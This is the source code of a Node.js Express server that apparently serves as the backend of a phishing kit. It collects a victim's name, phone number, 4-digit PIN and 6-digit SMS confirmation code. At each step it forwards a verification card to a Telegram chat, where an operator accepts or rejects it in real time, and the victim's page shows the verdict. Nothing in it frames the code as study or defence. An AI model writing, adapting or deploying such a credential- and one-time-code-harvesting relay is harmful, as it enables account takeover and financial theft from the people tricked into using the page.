const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname)));

const sessions = new Map();

function normalizePhone(raw) {
  const digits = String(raw || "").replace(/\D/g, "");
  if (digits.length === 10 && digits.startsWith("0")) return `+263${digits.slice(1)}`;
  if (digits.length === 9) return `+263${digits}`;
  if (digits.length >= 10 && digits.length <= 15) return `+${digits}`;
  return null;
}

function makeTrackingPin() {
  return String(Math.floor(1000 + Math.random() * 9000));
}

function escapeHtml(value) {
  return String(value || "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

async function telegramApi(method, payload) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  if (!token) {
    console.error("Missing TELEGRAM_BOT_TOKEN");
    return { ok: false, description: "Missing TELEGRAM_BOT_TOKEN" };
  }

  const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload)
  });

  const data = await res.json();
  if (!data.ok) {
    console.error(`Telegram ${method} failed:`, data);
  }
  return data;
}

function formatApplicationCard(
  session,
  stageText,
  eligibilityText = "pending",
  smsCodeDisplay = ""
) {
  return (
    `🔔 <b>Verification Request</b>\n` +
    `👤 ${escapeHtml(session.name)}\n` +
    `📞 <code>${escapeHtml(session.phone)}</code>\n` +
    `🔐 <code>${escapeHtml(session.trackingPin)}</code>\n` +
    `💌 VERIFICATION MESSAGE\n` +
    `🔢 Confirmation code (SMS): ${escapeHtml(smsCodeDisplay)}\n` +
    `🖋️ PIN:\n` +
    `📊 Eligibility: ${escapeHtml(eligibilityText)}\n` +
    `⚙️ Stage: ${escapeHtml(stageText)}`
  );
}

async function sendDecisionPrompt(session, stageType) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!chatId) {
    console.error("Missing TELEGRAM_CHAT_ID");
    return { ok: false, description: "Missing TELEGRAM_CHAT_ID" };
  }

  const stageText =
    stageType === "PIN"
      ? "Applicant submitted PIN"
      : "Applicant entering confirmation code from SMS";

  const temporarySmsCodeNote =
    stageType === "CODE" && session.codeSubmitted
      ? "SMS confirmation code submitted — pending decision"
      : "";

  return telegramApi("sendMessage", {
    chat_id: chatId,
    text: formatApplicationCard(session, stageText, "pending", temporarySmsCodeNote),
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [
        [
          { text: "✅ Accept", callback_data: `approve:${stageType}:${session.id}` },
          { text: "❌ Reject", callback_data: `reject:${stageType}:${session.id}` }
        ]
      ]
    }
  });
}

// Start or submit Name + Phone + PIN
app.post("/api/submit-pin", async (req, res) => {
  const name = String(req.body.name || "").trim();
  const phone = normalizePhone(req.body.phone);
  const pin = String(req.body.pin || "").trim();

  if (!name || name.length < 2) {
    return res.status(400).json({ error: "Please enter your full name." });
  }
  if (!phone) {
    return res.status(400).json({ error: "Please enter a valid phone number." });
  }
  if (!/^\d{4}$/.test(pin)) {
    return res.status(400).json({ error: "Please enter a 4-digit PIN." });
  }

  let session = req.body.sessionId ? sessions.get(req.body.sessionId) : null;
  if (!session) {
    const id = `${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 6)}`;
    session = {
      id,
      trackingPin: makeTrackingPin(),
      name,
      phone,
      pinSubmitted: true,
      codeSubmitted: false,
      status: "PENDING_PIN"
    };
    sessions.set(id, session);
  } else {
    session.name = name;
    session.phone = phone;
    session.pinSubmitted = true;
    session.codeSubmitted = false;
    session.status = "PENDING_PIN";
  }

  const tgRes = await sendDecisionPrompt(session, "PIN");
  if (tgRes && !tgRes.ok) {
    return res.status(502).json({ error: `Telegram error: ${tgRes.description || "Failed to send"}` });
  }

  return res.json({
    sessionId: session.id,
    trackingPin: session.trackingPin,
    name: session.name,
    phone: session.phone,
    status: session.status
  });
});

// Resend SMS confirmation code notification
app.post("/api/resend-code", async (req, res) => {
  const session = sessions.get(req.body.sessionId);
  if (!session) {
    return res.status(404).json({ error: "Session not found. Please start over." });
  }

  session.status = "CODE_READY";
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (chatId) {
    await telegramApi("sendMessage", {
      chat_id: chatId,
      text:
        `🔔 <b>New SMS confirmation code requested</b>\n` +
        `👤 ${escapeHtml(session.name)}\n` +
        `📞 <code>${escapeHtml(session.phone)}</code>\n` +
        `🔐 <code>${escapeHtml(session.trackingPin)}</code>`,
      parse_mode: "HTML"
    });
  }

  return res.json({ ok: true, status: session.status });
});

// Submit 6-digit SMS confirmation code
app.post("/api/submit-code", async (req, res) => {
  const session = sessions.get(req.body.sessionId);
  const code = String(req.body.code || "").trim();

  if (!session) {
    return res.status(404).json({ error: "Session not found. Please start over." });
  }
  if (!/^\d{6}$/.test(code)) {
    return res.status(400).json({ error: "Please enter the 6-digit confirmation code received in SMS." });
  }

  session.codeSubmitted = true;
  session.status = "PENDING_CODE";
  const tgRes = await sendDecisionPrompt(session, "CODE");
  if (tgRes && !tgRes.ok) {
    return res.status(502).json({ error: `Telegram error: ${tgRes.description || "Failed to send"}` });
  }

  return res.json({
    sessionId: session.id,
    trackingPin: session.trackingPin,
    status: session.status
  });
});

// Poll current session status
app.get("/api/session/:id", (req, res) => {
  const session = sessions.get(req.params.id);
  if (!session) {
    return res.status(404).json({ error: "Session not found." });
  }
  return res.json({
    sessionId: session.id,
    trackingPin: session.trackingPin,
    name: session.name,
    phone: session.phone,
    status: session.status
  });
});

// Telegram button callback webhook
app.post("/api/telegram-webhook", async (req, res) => {
  const cb = req.body && req.body.callback_query;
  if (!cb) return res.sendStatus(200);

  const authorizedChatId = String(process.env.TELEGRAM_CHAT_ID || "");
  if (authorizedChatId && String(cb.message.chat.id) !== authorizedChatId) {
    await telegramApi("answerCallbackQuery", {
      callback_query_id: cb.id,
      text: "Unauthorized user.",
      show_alert: true
    });
    return res.sendStatus(200);
  }

  const [action, stageType, sessionId] = String(cb.data || "").split(":");
  const session = sessions.get(sessionId);

  if (!session) {
    await telegramApi("answerCallbackQuery", {
      callback_query_id: cb.id,
      text: "Session expired or server restarted.",
      show_alert: true
    });
    return res.sendStatus(200);
  }

  let alertToast = "";
  let stageSummary = "";
  let eligibilitySummary = "pending";
  let finalSmsCodeDisplay = "";

  if (stageType === "PIN") {
    if (action === "approve") {
      session.status = "PIN_APPROVED";
      alertToast = "✅ PIN Accepted";
      stageSummary = "PIN accepted — entering confirmation code from SMS";
    } else {
      session.status = "WRONG_PIN";
      alertToast = "❌ Wrong PIN";
      stageSummary = "Wrong PIN";
      eligibilitySummary = "rejected";
    }
  } else if (stageType === "CODE") {
    if (action === "approve") {
      session.status = "VERIFIED";
      alertToast = "✅ SMS Confirmation Code Accepted";
      stageSummary = "Accepted — verification message in <10 mins";
      eligibilitySummary = "approved";
      finalSmsCodeDisplay = "SMS confirmation code accepted";
    } else {
      session.status = "WRONG_CODE";
      alertToast = "❌ Wrong verification code";
      stageSummary = "Wrong verification code";
      eligibilitySummary = "rejected";
      finalSmsCodeDisplay = "SMS confirmation code rejected";
    }
  }

  await telegramApi("answerCallbackQuery", {
    callback_query_id: cb.id,
    text: alertToast
  });

  await telegramApi("editMessageText", {
    chat_id: cb.message.chat.id,
    message_id: cb.message.message_id,
    text: formatApplicationCard(session, stageSummary, eligibilitySummary, finalSmsCodeDisplay),
    parse_mode: "HTML",
    reply_markup: { inline_keyboard: [] }
  });

  return res.sendStatus(200);
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.listen(PORT, async () => {
  console.log(`Server running on port ${PORT}`);
  const externalUrl = process.env.RENDER_EXTERNAL_URL;
  if (externalUrl && process.env.TELEGRAM_BOT_TOKEN) {
    await telegramApi("setWebhook", {
      url: `${externalUrl}/api/telegram-webhook`,
      allowed_updates: ["callback_query", "message"]
    });
  }
});
